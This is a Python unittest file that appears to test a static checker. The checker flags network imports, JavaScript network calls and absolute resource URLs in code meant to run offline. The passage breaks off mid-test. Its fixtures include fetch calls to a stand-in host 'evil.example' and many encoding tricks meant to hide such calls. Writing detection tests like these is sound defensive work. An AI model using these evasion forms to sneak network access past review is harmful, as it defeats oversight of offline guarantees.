"""offline-promise: each network use it must flag under a declared offline path, and clean decoys it must not.

Handoff HO-LYD-20261201-HRJ7 (trust-boundaries row 31). Generalises the static half of Fathom's
tests/test_offline.py: forbidden network imports with a scoped exception, and generated HTML that
loads nothing from outside. The runtime half (socket denial in a fresh process) stays in Fathom.
"""
import importlib.util
import itertools
import json
import os
from pathlib import Path
import random
import subprocess
import tempfile
import time
import unittest
import urllib.parse

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("kit_run_offline", ROOT / "kit/run.py")
kit = importlib.util.module_from_spec(spec)
spec.loader.exec_module(kit)

POLICY = {"optional": True}


class OfflinePromise(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.repo = Path(self.temp.name) / "repo"
        (self.repo / "src").mkdir(parents=True)
        self.config = {"paths": ["src"]}

    def write(self, rel, text):
        path = self.repo / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)

    def run_module(self):
        return kit.offline_promise(self.repo.resolve(), self.config, POLICY)

    def flags(self, rel, text, *needles):
        self.write(rel, text)
        with self.assertRaises(kit.KitError) as caught:
            self.run_module()
        for needle in needles:
            self.assertIn(needle, str(caught.exception))
        return str(caught.exception)

    def clean(self, rel, text):
        self.write(rel, text)
        return self.run_module()

    # --- Python: imports and calls -------------------------------------------------------------

    def test_python_network_imports_fail(self):
        for source, what in [("import socket\n", "socket"), ("import requests\n", "requests"),
                             ("import httpx as h\n", "httpx"), ("from aiohttp import ClientSession\n", "aiohttp"),
                             ("import urllib.request\n", "urllib.request"), ("from urllib import request\n", "urllib.request"),
                             ("from http import client\n", "http.client"), ("import http.client as hc\n", "http.client"),
                             ("from asyncio import open_connection\n", "asyncio.open_connection")]:
            with self.subTest(source=source):
                self.flags("src/a.py", source, "src/a.py", what)

    def test_python_dynamic_import_and_dotted_use_fail(self):
        self.flags("src/a.py", "mod = __import__('socket')\n", "socket")
        self.flags("src/a.py", "import importlib\nm = importlib.import_module('requests')\n", "requests")
        self.flags("src/a.py", "import urllib\nurllib.request.urlopen('x')\n", "urllib.request")
        self.flags("src/a.py", "import asyncio\nasyncio.open_connection('h', 1)\n", "asyncio.open_connection")
        # Codex on #33 (5fb9fdd): the module name passed as the name= keyword.
        self.flags("src/a.py", "import importlib\ns = importlib.import_module(name='socket')\n", "socket")
        self.flags("src/a.py", "s = __import__(name='socket')\n", "socket")
        self.assertEqual(self.clean("src/a.py", "import importlib\nm = importlib.import_module(name='json')\n"), 1)

    def test_python_decoys_pass(self):
        # urllib.parse is string handling; a word in a string or comment is not an import; a local
        # attribute named like a module is not one; relative imports are the package's own.
        cases = self.clean("src/a.py", "import urllib.parse\nfrom urllib import parse\n# import socket\n"
                           "x = 'import requests'\nself_requests = obj.requests\nfrom . import socket_util\n"
                           "import json, http.cookies\n")
        self.assertEqual(cases, 1)

    def test_python_syntax_error_fails_closed(self):
        self.flags("src/a.py", "def (:\n", "src/a.py", "can't parse")

    # --- JavaScript ----------------------------------------------------------------------------

    def test_js_network_apis_fail(self):
        for source, what in [("fetch('https://example.com/x')", "fetch"),
                             ("const r = new XMLHttpRequest();", "XMLHttpRequest"),
                             ("const w = new WebSocket(url);", "WebSocket"),
                             ("const e = new EventSource('/s');", "EventSource"),
                             ("navigator.sendBeacon('/b', d);", "sendBeacon"),
                             ("fetch(url)", "fetch"),
                             ("window.fetch ('/api/x')", "fetch"),
                             ("import x from 'https://cdn.example.com/x.js';", "absolute-url cdn.example.com"),
                             ("const m = await import('//cdn.example.com/m.js');", "absolute-url cdn.example.com")]:
            with self.subTest(source=source):
                self.flags("src/app.js", source + "\n", "src/app.js", what)

    def test_js_relative_fetch_needs_the_adapter_flag(self):
        self.flags("src/app.js", "fetch('/api/week').then(r => r.json());\n", "fetch")
        self.config["same_origin_fetch"] = True
        self.assertEqual(self.clean("src/app.js", "fetch('/api/week').then(r => r.json());\n"
                                    "fetch(\"api/day\", {method: 'POST'});\nfetch(`./x`)\n"), 1)

    def test_js_same_origin_flag_does_not_cover_absolute_or_protocol_relative(self):
        self.config["same_origin_fetch"] = True
        for arg in ("'https://evil.example/x'", "'//evil.example/x'", "'\\\\evil.example/x'", "url", "`/api/${x}`",
                    "'http:evil.example'"):
            with self.subTest(arg=arg):
                self.flags("src/app.js", f"fetch({arg});\n", "fetch")

    def test_js_relative_literal_cannot_cover_a_colliding_absolute_one(self):
        # The check maps emptied literals back by a 32-bit digest; any absolute literal sharing that
        # digest anywhere in the file makes the call count as not relative.
        self.config["same_origin_fetch"] = True
        digest = 0x1234
        original = kit.zlib.crc32
        try:
            kit.zlib.crc32 = lambda data, *a: digest
            self.flags("src/app.js", "const a = 'https://evil.example';\nfetch('/api');\n", "fetch")
        finally:
            kit.zlib.crc32 = original

    def test_js_decoys_pass(self):
        # Words in comments and strings, a method merely named like an API, a relative src.
        text = ("// fetch('https://example.com') is how we'd do it online\n"
                "/* new WebSocket(x) */\nconst label = 'XMLHttpRequest is not used';\n"
                "store.prefetch(items);\nconst img = '<img src=\"img/a.png\">';\nconst refetchCount = 1;\n")
        self.assertEqual(self.clean("src/app.js", text), 1)

    # --- HTML, CSS and absolute URLs -----------------------------------------------------------

    def test_absolute_resource_urls_fail(self):
        for rel, source in [("src/i.html", '<script src="https://cdn.example.com/x.js"></script>'),
                            ("src/i.html", "<link rel=stylesheet href='//cdn.example.com/s.css'>"),
                            ("src/i.html", '<a href="https://cdn.example.com/site">site</a>'),
                            ("src/i.html", '<img SRC = "http://cdn.example.com/a.png">'),
                            ("src/s.css", "body { background: url(https://cdn.example.com/a.png) }"),
                            ("src/s.css", "@import 'https://cdn.example.com/s.css';"),
                            ("src/app.js", "img.src = 'https://cdn.example.com/a.png';")]:
            with self.subTest(source=source):
                self.flags(rel, source + "\n", rel, "absolute-url cdn.example.com")

    def test_local_resources_pass(self):
        self.assertEqual(self.clean("src/i.html", '<script src="app.js"></script><link href="/s.css">'
                                    '<img src="data:image/png;base64,AAAA"><a href="#top">top</a>\n'
                                    "<p>See https://example.com in the docs.</p>\n"), 1)

    def test_html_markup_before_a_script_cannot_hide_it(self):
        # Dissent review: read whole, "</div>" looked like a regex and "https://" like a comment.
        for source, what in [('<div></div><script>fetch("https://example.com")</script>', "fetch"),
                             ("<b>x</b><script>new XMLHttpRequest()</script>", "XMLHttpRequest"),
                             ("<p>Don't worry</p><script>new WebSocket(u)</script>", "WebSocket"),
                             ('<button onclick="navigator.sendBeacon(u)">x</button>', "sendBeacon")]:
            with self.subTest(source=source):
                self.flags("src/i.html", source + "\n", what)

    def test_css_inside_markup_script_and_python_fails(self):
        for rel, source in [("src/i.html", "<style>body{background:url(https://cdn.example.com/a.png)}</style>"),
                            ("src/i.html", "<style>@import url('https://cdn.example.com/s.css')</style>"),
                            ("src/i.html", "<div style=\"background:url('//cdn.example.com/a.png')\"></div>"),
                            ("src/app.js", "el.style.backgroundImage = 'url(https://cdn.example.com/a.png)';"),
                            ("src/report.py", "HTML = '<script src=\"https://cdn.example.com/x.js\"></script>'")]:
            with self.subTest(source=source):
                self.flags(rel, source + "\n", "absolute-url cdn.example.com")

    def test_codex_review_forms(self):
        # Codex on #33: escaped schemes, srcset's later candidates, unquoted handlers, optional chaining.
        self.config["same_origin_fetch"] = True
        for rel, source, what in [("src/app.js", "fetch('https\\x3a//evil.example/x');", "fetch"),
                                  ("src/app.js", "fetch('\\u002f/evil.example/x');", "fetch"),
                                  ("src/i.html", '<img src="a.png" srcset="a.png 1x, https://cdn.example.com/b.png 2x">',
                                   "absolute-url cdn.example.com"),
                                  ("src/i.html", "<body onload=fetch(url)>", "fetch"),
                                  ("src/app.js", "globalThis.fetch?.('https://evil.example/x');", "fetch"),
                                  ("src/app.js", "window?.fetch('https://evil.example/x');", "fetch"),
                                  ("src/app.js", "online?fetch('https://evil.example/x'):null;", "fetch"),
                                  ("src/app.js", "cached??fetch('https://evil.example/x');", "fetch")]:
            with self.subTest(source=source):
                self.flags(rel, source + "\n", what)
        (self.repo / "src/app.js").unlink()
        self.assertEqual(self.clean("src/i.html", '<img srcset="a.png 1x, b.png 2x"><body onload=init()>\n'), 1)

    def test_codex_security_review_forms(self):
        # Codex security review on #33 (31d89b6): HTML references, URL controls, Go import comments,
        # CSS escapes, parenthesized callees.
        self.config["same_origin_fetch"] = True
        for rel, source, what in [("src/i.html", "<body onload=\"fetch&#40;&#39;https://evil.example/x&#39;&#41;\">", "fetch"),
                                  ("src/i.html", '<img src="https&#58;//cdn.example.com/x">', "absolute-url cdn.example.com"),
                                  ("src/app.js", "fetch('\x01https://evil.example/x');", "fetch"),
                                  ("src/app.js", "fetch('h\tttps://evil.example/x');", "fetch"),
                                  ("src/main.go", 'package main\nimport h /* client */ "net/http"\nfunc f() { h.Get("x") }\n', "http.Get"),
                                  ("src/s.css", "body{background:url(https\\3a //cdn.example.com/x)}", "absolute-url cdn.example.com"),
                                  ("src/s.css", "body{background:url(\\2f\\2f cdn.example.com/x)}", "absolute-url cdn.example.com"),
                                  ("src/app.js", "(fetch)('https://evil.example/x');", "fetch"),
                                  ("src/app.js", "(globalThis.fetch)('/api');", "fetch"),
                                  # Codex on #33 (b25e067): composed decoders, encoded controls, and
                                  # a "/*" in a line comment.
                                  ("src/i.html", '<div style="background:url(https\\3a &#47;&#47;cdn.example.com/x)"></div>',
                                   "absolute-url cdn.example.com"),
                                  ("src/i.html", '<img src="h&#9;ttps://cdn.example.com/x">', "absolute-url cdn.example.com"),
                                  ("src/i.html", "<img src=h&#9;ttps://cdn.example.com/x>", "absolute-url cdn.example.com"),
                                  ("src/i.html", "<img src=h&NewLine;ttps://cdn.example.com/x>", "absolute-url cdn.example.com"),
                                  ("src/main.go", 'package main\n// This /* is a line comment.\nimport "net/http"\n'
                                   '// End */.\nfunc f() { http.Get("x") }\n', "http.Get")]:
            with self.subTest(source=source):
                for stale in ("src/app.js", "src/i.html", "src/main.go", "src/s.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)
        self.config["same_origin_fetch"] = False
        self.flags("src/app.js", "(fetch)('/api');\n", "fetch")

    def test_unquoted_attribute_keeps_its_delimiter(self):
        # Codex on #33 (fedda3a): the allow line for the real host must be enough.
        self.write("src/i.html", "<img src=https://cdn.example.com\nalt=logo>\n")
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url cdn.example.com", "reason": "logo"}]
        self.assertEqual(self.run_module(), 1)

    def test_control_references_are_whole_references_only(self):
        # Codex on #33 (40a7697): "&Tab" needs ";", and "&#100;" is "d", not a line break.
        self.assertEqual(self.clean("src/i.html", '<img src="&Tab//cdn.example.com/x"><img src="a&#100;//cdn.example.com/x">\n'), 1)

    def test_extra_separators_and_raw_go_imports(self):
        # Codex security review on #33 (6c74ae6).
        for rel, source, what in [("src/i.html", '<img src="///cdn.example.com/x">', "absolute-url cdn.example.com"),
                                  ("src/s.css", "body{background:url(////cdn.example.com/x)}", "absolute-url cdn.example.com"),
                                  ("src/app.js", "import x from 'https:///cdn.example.com/x.js';", "absolute-url cdn.example.com"),
                                  ("src/main.go", "package main\nimport h `net/http`\nfunc f() { h.Get(\"x\") }\n", "http.Get"),
                                  ("src/main.go", "package main\nimport . `net/http`\n", "net/http dot-import"),
                                  ("src/main.go", 'package main\nimport h "net\\x2fhttp"\nfunc f() { h.Get("x") }\n', "escaped import path"),
                                  ("src/main.go", 'package main\nimport (\n\tn "\\x6eet"\n)\n', "escaped import path")]:
            with self.subTest(source=source):
                for stale in ("src/app.js", "src/i.html", "src/main.go", "src/s.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)

    def test_go_escaped_strings_outside_imports_pass(self):
        # Codex on #33 (d8d1090): only import specs are checked for escapes.
        self.assertEqual(self.clean("src/main.go", 'package main\nimport (\n\t"fmt"\n\t"strings"\n)\n'
                                    'func f() string {\n\treturn "hello\\n"\n}\nvar xs = []string{\n\t"a\\tb",\n}\n'), 1)

    def test_aliases_and_vue_handlers(self):
        # Codex on #33 (f69169a): an aliased module, and Vue's @click / v-on: handlers.
        self.flags("src/a.py", "import asyncio as aio\naio.open_connection('h', 80)\n", "asyncio.open_connection")
        self.flags("src/a.py", "from urllib import request as r\n", "urllib.request")
        self.flags("src/a.py", "def f():\n    import asyncio as aio\n    aio.open_connection('h', 80)\n"
                   "def g():\n    import math as aio\n    return aio.pi\n", "asyncio.open_connection")
        (self.repo / "src/a.py").write_text("x = 1\n")
        self.flags("src/c.vue", "<template><button @click=\"fetch('https://evil.example/x')\">x</button></template>\n", "fetch")
        self.flags("src/c.vue", "<template><button v-on:click.prevent='fetch(u)'>x</button></template>\n", "fetch")
        self.assertEqual(self.clean("src/c.vue", "<template><button @click=\"load()\">x</button></template>\n"), 2)

    def test_unquoted_srcset(self):
        # Codex security review on #33 (c2b0d8f).
        self.flags("src/i.html", "<img srcset=local.png&#32;1x,https://cdn.example.com/x&#32;2x>\n", "absolute-url cdn.example.com")
        self.flags("src/i.html", "<img srcset=local.png&#32;1x&#44;https://cdn.example.com/x&#32;2x>\n", "absolute-url cdn.example.com")
        self.assertEqual(self.clean("src/i.html", "<img srcset=a.png&#32;1x,b.png&#32;2x>\n"), 1)
        # Decoded once: &amp;sol; is the text "&sol;", a relative path (Codex on #33, aa4c16c).
        self.assertEqual(self.clean("src/i.html", '<img srcset="&amp;sol;&amp;sol;cdn.example.com/x 1x">\n'), 1)

    def test_single_separator_quotes_and_go_semicolons(self):
        # Codex security review on #33 (bc44b3c).
        for rel, source, what in [("src/i.html", '<img src="http:/cdn.example.com/x">', "absolute-url cdn.example.com"),
                                  ("src/s.css", "body{background:url(https:cdn.example.com/x)}", "absolute-url cdn.example.com"),
                                  ("src/i.html", "<img srcset=\"local'file.png 1x, https://cdn.example.com/x 2x\">", "absolute-url cdn.example.com"),
                                  ("src/i.html", "<img srcset='local\"file.png 1x, https://cdn.example.com/x 2x'>", "absolute-url cdn.example.com"),
                                  ("src/main.go", 'package main\nimport ("fmt"; h "net/http")\nfunc f() { h.Get("x"); fmt.Println() }\n', "http.Get")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/main.go", "src/s.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)

    def test_controls_importer_aliases_and_go_declarations(self):
        # Codex security review on #33 (f8ed6d4).
        for rel, source, what in [("src/i.html", '<img src="\x01https://cdn.example.com/x">', "absolute-url cdn.example.com"),
                                  ("src/a.py", "from importlib import import_module as im\ns = im('socket')\n", "socket"),
                                  ("src/a.py", "from builtins import __import__ as imp\ns = imp('socket')\n", "socket"),
                                  ("src/main.go", 'package main\nimport "fmt"; import h "net/http"\nfunc f() { h.Get("x"); fmt.Println() }\n', "http.Get")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/main.go", "src/a.py"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)

    def test_interior_controls_and_same_line_go_blocks(self):
        # Codex on #33 (fa8349a): a control inside a scheme is a relative path; a grouped import
        # after ";" on one line still counts.
        self.assertEqual(self.clean("src/i.html", '<img src="ht&#1;tps://cdn.example.com/x"><img src="ht\x01tps://cdn.example.com/y">\n'), 1)
        self.flags("src/main.go", 'package main; import (h "net/http"); func main() { h.Get("x") }\n', "http.Get")

    def test_null_reference_and_import_text_in_strings(self):
        # Codex on #33 (63621f2): &#0; is U+FFFD, a relative path; an import block inside a Go
        # string is text.
        self.assertEqual(self.clean("src/i.html", '<img src="&#0;https://cdn.example.com/x">\n'), 1)
        self.assertEqual(self.clean("src/main.go", 'package main\nconst example = `import (. "net/http")`\n'
                                    'const other = "x; import h \\"net\\""\n'), 2)

    def test_go_newline_after_import_and_srcset_controls(self):
        # Codex security review on #33 (1430e3c).
        for rel, source, what in [("src/main.go", 'package main\nimport\n(h "net/http")\nfunc f() { h.Get("x") }\n', "http.Get"),
                                  ("src/main.go", 'package main\nimport\nh "net/http"\nfunc f() { h.Get("x") }\n', "http.Get"),
                                  ("src/i.html", '<img srcset="local.png 1x, &#1;https://cdn.example.com/x 2x">', "absolute-url cdn.example.com")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/main.go"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)

    def test_escaped_module_specifiers_and_tight_go_import(self):
        # Codex on #33 (ae93ceb): JS escapes in a module specifier fail closed; Go needs no space
        # between import and its path.
        for rel, source, what in [("src/app.js", "import '\\x68ttps://cdn.example.com/m.js';", "escaped module specifier"),
                                  ("src/app.js", "import x from '\\u002f/cdn.example.com/m.js';", "escaped module specifier"),
                                  ("src/app.js", "const m = await import('\\x2f\\x2fcdn.example.com/m.js');", "escaped module specifier"),
                                  ("src/main.go", 'package main\nimport"net/http"\nfunc f() { http.Get("x") }\n', "http.Get"),
                                  ("src/main.go", 'package main\nimport`net/http`\nfunc f() { http.Get("x") }\n', "http.Get")]:
            with self.subTest(source=source):
                for stale in ("src/app.js", "src/main.go"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)
        for stale in ("src/app.js", "src/main.go"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/app.js", "import x from './a.js';\nconst s = '\\x41';\n"), 1)
        (self.repo / "src/app.js").unlink()
        self.assertEqual(self.clean("src/main.go", 'package main\nimport"fmt"\nvar importer = "x"\n'), 1)
        # Codex on #33 (6f02eb2): an alias or "." may sit right against the path too.
        for source, what in [('package main\nimport h"net/http"\nfunc f() { h.Get("x") }\n', "http.Get"),
                             ('package main\nimport ."net/http"\nfunc f() { Get("x") }\n', "net/http dot-import"),
                             ('package main\nimport."net/http"\nfunc f() { Get("x") }\n', "net/http dot-import"),
                             ('package main\nimport (\n\th"net/http"\n)\nfunc f() { h.Get("x") }\n', "http.Get")]:
            with self.subTest(source=source):
                (self.repo / "src/main.go").unlink(missing_ok=True)
                self.flags("src/main.go", source, what)
        (self.repo / "src/main.go").unlink()
        self.assertEqual(self.clean("src/main.go", 'package main\nimport f"fmt"\nfunc g() { f.Println("x") }\n'), 1)

    def test_js_line_terminators_end_comments(self):
        # Codex on #33 (b5ca078): a // comment ends at any JS line terminator (\r, U+2028,
        # U+2029), not only \n.
        for end in ("\u2028", "\u2029", "\r"):
            for source, what in [(f"// offline helper{end}fetch(url);", "fetch"),
                                 (f"import // CDN{end}'https://cdn.example.com/m.js';", "absolute-url cdn.example.com")]:
                with self.subTest(end=repr(end), source=source[:12]):
                    (self.repo / "src/app.js").unlink(missing_ok=True)
                    self.flags("src/app.js", source + "\n", what)
        (self.repo / "src/app.js").unlink()
        self.assertEqual(self.clean("src/app.js", "// fetch(url) is not used here\u2028const x = 1;\n"), 1)

    def test_srcset_whitespace_and_css_continuations(self):
        # Codex on #33 (e2f5acd): whitespace in srcset (an encoded tab too) separates a URL from its
        # descriptor, so the finding names the real host and its allow line clears it.
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url cdn.example.com", "reason": "logo"}]
        for markup in ['<img srcset="https://cdn.example.com&#9;1x">', '<img srcset="https://cdn.example.com\t1x">',
                       '<img srcset="a.png 1x, https://cdn.example.com&#10;2x">', "<img srcset=https://cdn.example.com&#9;1x>"]:
            with self.subTest(markup=markup):
                self.assertEqual(self.clean("src/i.html", markup + "\n"), 1)
        (self.repo / "src/i.html").unlink()
        self.config["allow"] = []
        # A backslash before a line break inside a CSS string is a continuation: it goes.
        for source in ['a{background:url("ht\\\ntps://cdn.example.com/x.png")}',
                       "a{background:url('https:/\\\r\n/cdn.example.com/x.png')}",
                       'a{background-image:image-set("ht\\\ntps://cdn.example.com/x.png" 1x)}']:
            with self.subTest(source=source):
                (self.repo / "src/s.css").unlink(missing_ok=True)
                self.flags("src/s.css", source + "\n", "absolute-url cdn.example.com")
        (self.repo / "src/s.css").unlink()
        self.assertEqual(self.clean("src/s.css", 'a{background:url("local\\\n.png")}\n'), 1)

    def test_css_escaped_hosts_are_decoded_first(self):
        # Codex on #33 (86590fe): a CSS escape in a url() host is decoded before the host is read,
        # so the raw spelling doesn't add a host fragment ("cdn") the allow line can't name.
        self.config["allow"] = [{"path": "src/s.css", "match": "absolute-url cdn.example.com", "reason": "logo"}]
        for source in ['a{background:url("https://cdn\\.example.com/x.png")}',
                       'a{background:url("https://cdn\\2e example.com/x.png")}',
                       "a{background-image:image-set('https://cdn\\.example.com/x.png' 1x)}"]:
            with self.subTest(source=source):
                self.assertEqual(self.clean("src/s.css", source + "\n"), 1)
        (self.repo / "src/s.css").unlink()
        self.config["allow"] = []
        # The decoded host is still found.
        self.flags("src/s.css", 'a{background:url("https://cdn\\.example.com/x.png")}\n', "absolute-url cdn.example.com")
        (self.repo / "src/s.css").unlink()
        # An HTML attribute isn't CSS: a backslash there is a path separator, so the host is "cdn".
        self.flags("src/i.html", '<img src="https://cdn\\.example.com/x.png">\n', "absolute-url cdn")

    def test_jsx_text_apostrophes_hide_nothing(self):
        # Codex on #33 (854114a): apostrophes in JSX text aren't string quotes, so a pair of them
        # can't hide the handler between them.
        for rel, source in [("src/c.jsx", "const C = () => {\n  return <div>Don't <button onClick={() => fetch(url)}>Load</button> until it's ready</div>;\n};"),
                            ("src/c.tsx", "export const C = () => (\n  <p>It's <b>{fetch(url) && 'x'}</b> isn't it</p>\n);"),
                            ("src/c.jsx", "const C = () => <>Don't {new WebSocket(u)} won't</>;")]:
            with self.subTest(source=source[:40]):
                for stale in ("src/c.jsx", "src/c.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "src/c.")
        for stale in ("src/c.jsx", "src/c.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/c.jsx", "const C = () => <div title=\"a 'b'\">Don't {load(url)} it's fine, if a < b</div>;\n"), 1)

    def test_go_strings_read_by_go_rules(self):
        # Codex on #33 (4920799): a Go raw string has no escapes, so `C:\` ends at its backtick and
        # can't hide the code after it; a rune literal '"' opens no string either.
        for source in ['package main\nimport "net/http"\nconst dir = `C:\\`\nfunc main() { http.Get("https://example.com") }\n',
                       'package main\nimport "net/http"\nvar q = \'"\'\nfunc main() { http.Get("x") }\nvar r = "\\""\n',
                       'package main\nimport "net/http"\nvar q = \'`\'\nfunc main() { http.Get("x") }\nvar r = `y`\n']:
            with self.subTest(source=source[35:60]):
                (self.repo / "src/main.go").unlink(missing_ok=True)
                self.flags("src/main.go", source, "http.Get")
        (self.repo / "src/main.go").unlink()
        import time
        for evil in ['"\\' * 40000, "'\\" * 40000, "/*" * 40000]:
            start = time.monotonic()
            kit._go_code(evil)
            self.assertLess(time.monotonic() - start, 0.5)
        self.assertEqual(self.clean("src/main.go", 'package main\nimport "net/http"\nconst dir = `C:\\`\nvar s = "http.Get(x)" // http.Get(y)\nfunc f(r *http.Request) {}\n'), 1)

    def test_character_references_name_one_host(self):
        # Codex on #33 (7380a44): a character reference in a host is decoded before the host is read,
        # so the raw spelling doesn't add a fragment ("cdn&") the allow line can't name.
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url cdn.example.com", "reason": "logo"}]
        for markup in ['<img src="https://cdn&#46;example.com/x">', "<img src=https://cdn&period;example.com/x>",
                       '<div style="background:url(https://cdn&#46;example.com/x)"></div>',
                       '<img src="https://cdn&#x2e;example.com/x">']:
            with self.subTest(markup=markup):
                self.assertEqual(self.clean("src/i.html", markup + "\n"), 1)
        (self.repo / "src/i.html").unlink()
        self.config["allow"] = []
        self.flags("src/i.html", '<img src="https://cdn&#46;example.com/x">\n', "absolute-url cdn.example.com")

    def test_star_imports_and_split_hosts(self):
        # Codex on #33 (6a204bf): a star import brings in the module's forbidden members.
        for source, what in [("from asyncio import *\nasync def f():\n    await open_connection('h', 1)\n", "asyncio.open_connection"),
                             ("from xmlrpc import *\n", "xmlrpc.client")]:
            with self.subTest(source=source):
                (self.repo / "src/a.py").unlink(missing_ok=True)
                self.flags("src/a.py", source, what)
        (self.repo / "src/a.py").unlink()
        self.assertEqual(self.clean("src/a.py", "from json import *\nfrom os.path import *\n"), 1)
        (self.repo / "src/a.py").unlink()
        # A tab or line break inside a quoted URL is dropped by the URL parser, so the host doesn't
        # stop there; an unquoted value still ends at a literal one.
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url cdn.example.com", "reason": "logo"}]
        for markup in ['<img src="https://cdn.&#9;example.com/x">', '<img src="https://cdn.\nexample.com/x">',
                       '<img src="https://cdn.&NewLine;example.com/x">', "<img src=https://cdn.&#9;example.com/x>"]:
            with self.subTest(markup=markup):
                self.assertEqual(self.clean("src/i.html", markup + "\n"), 1)
        (self.repo / "src/i.html").unlink()
        self.config["allow"] = []
        self.flags("src/i.html", "<img src=https://cdn.\talt=x>\n", "absolute-url cdn.")

    def test_template_expressions_outside_handlers(self):
        # Codex on #33 (a99e25f): Svelte and Vue template expressions run when the component
        # renders, so they're read as code too.
        for rel, source, what in [("src/c.svelte", "{#await fetch('https://evil.example/x')}<p>Loading</p>{/await}", "fetch"),
                                  ("src/c.svelte", "<p>{new WebSocket(u)}</p>", "WebSocket"),
                                  ("src/c.vue", "<template><p>{{ fetch(url) }}</p></template>", "fetch"),
                                  ("src/c.vue", '<template><img :src="fetch(url)"></template>', "fetch"),
                                  ("src/c.vue", "<template><div v-if='fetch(url)'></div></template>", "fetch"),
                                  ("src/c.vue", '<template><div v-bind:title="new EventSource(u)"></div></template>', "EventSource")]:
            with self.subTest(source=source):
                for stale in ("src/c.svelte", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)
        for stale in ("src/c.svelte", "src/c.vue"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/c.svelte", "<script>let n = 1;</script>{#if n}<p>{n} items, fetching none</p>{/if}<style>p{color:red}</style>\n"), 1)
        (self.repo / "src/c.svelte").unlink()
        self.assertEqual(self.clean("src/c.vue", '<template><p :title="label">{{ count }} fetched</p></template>\n'), 1)
        (self.repo / "src/c.vue").unlink()
        # Codex on #33 (e1f58f6): a Svelte block tag ({/if}, {:else}) isn't JS, so its "/" can't
        # open a regex that hides the next expression.
        for source in ['{#if show}<p>Shown</p>{/if}<p>{fetch("https://evil.example/x")}</p>',
                       '{#if a}x{:else}y{/if}<p>{fetch(u)}</p>', '{#each xs as x}{x}{/each}{fetch(u)}', '{/if x}<p>a/b</p>{fetch(u)}']:
            with self.subTest(source=source):
                (self.repo / "src/c.svelte").unlink(missing_ok=True)
                self.flags("src/c.svelte", source + "\n", "fetch")
        (self.repo / "src/c.svelte").unlink()
        # Codex on #33 (9fb9707): in Vue only {{ }} runs; a single brace is text.
        for source in ["<template><p>{fetch(url)}</p></template>", '<template><p title="{fetch(url)}">x</p></template>']:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/c.vue", source + "\n"), 1)
        (self.repo / "src/c.vue").unlink()
        self.flags("src/c.vue", "<template><p>{{ a }} and {{ fetch(url) }}</p></template>\n", "fetch")
        (self.repo / "src/c.vue").unlink()
        # Braces in plain HTML or SVG are text, as are HTML comments in a component.
        for rel, source in [("src/i.html", "<pre>{fetch(url)}</pre><p title='{fetch(u)}'>x</p>"),
                            ("src/i.svg", "<svg><text>{fetch(url)}</text></svg>"),
                            ("src/c.svelte", "<!-- {fetch(url)} --><p>hi</p>"),
                            ("src/c.vue", '<template><!-- {{ fetch(url) }} --><p title="fetch(u)">x</p></template>')]:
            with self.subTest(rel=rel):
                for stale in ("src/i.html", "src/i.svg", "src/c.svelte", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)

    def test_url_schemes_any_case(self):
        # Codex on #33 (9fb9707): a URL scheme is case-insensitive.
        for rel, source in [("src/app.js", "import 'HTTPS://cdn.example.com/x.js';"),
                            ("src/app.js", "const m = await import('Https://cdn.example.com/m.js');"),
                            ("src/i.html", '<img srcset="HTTPS://cdn.example.com/x.png 1x">'),
                            ("src/i.html", '<img src="hTtP://cdn.example.com/x.png">'),
                            ("src/s.css", "a{background:url(HTTPS://cdn.example.com/x.png)}")]:
            with self.subTest(source=source):
                for stale in ("src/app.js", "src/i.html", "src/s.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "absolute-url cdn.example.com")

    def test_html_comments_and_vue_attribute_text(self):
        # Codex on #33 (f79c0d8): a handler inside an HTML comment never runs; Vue interpolates
        # {{ }} only in text, not in a static attribute.
        for rel, source in [("src/i.html", '<!-- <button onclick="fetch(url)">Load</button> -->'),
                            ("src/i.html", "<!-- <script>fetch(url)</script> -->"),
                            ("src/c.vue", '<template><p title="{{ fetch(url) }}">Text</p></template>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.html", "src/c.vue"):
            (self.repo / stale).unlink(missing_ok=True)
        # "<!--" inside a script string or an attribute value opens no comment.
        for source in ['<script>var s = "<!--"; fetch(u); // --></script>',
                       '<p title="<!--">x</p><button onclick="fetch(u)">y</button><p title="-->">z</p>',
                       "<!-- a --><button onclick=fetch(u)>y</button>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()
        self.flags("src/c.vue", '<template><p title="x">{{ fetch(url) }}</p></template>\n', "fetch")
        (self.repo / "src/c.vue").unlink()
        # Codex on #33 (8af81e0): a "<" inside {{ }} is JS, not a tag.
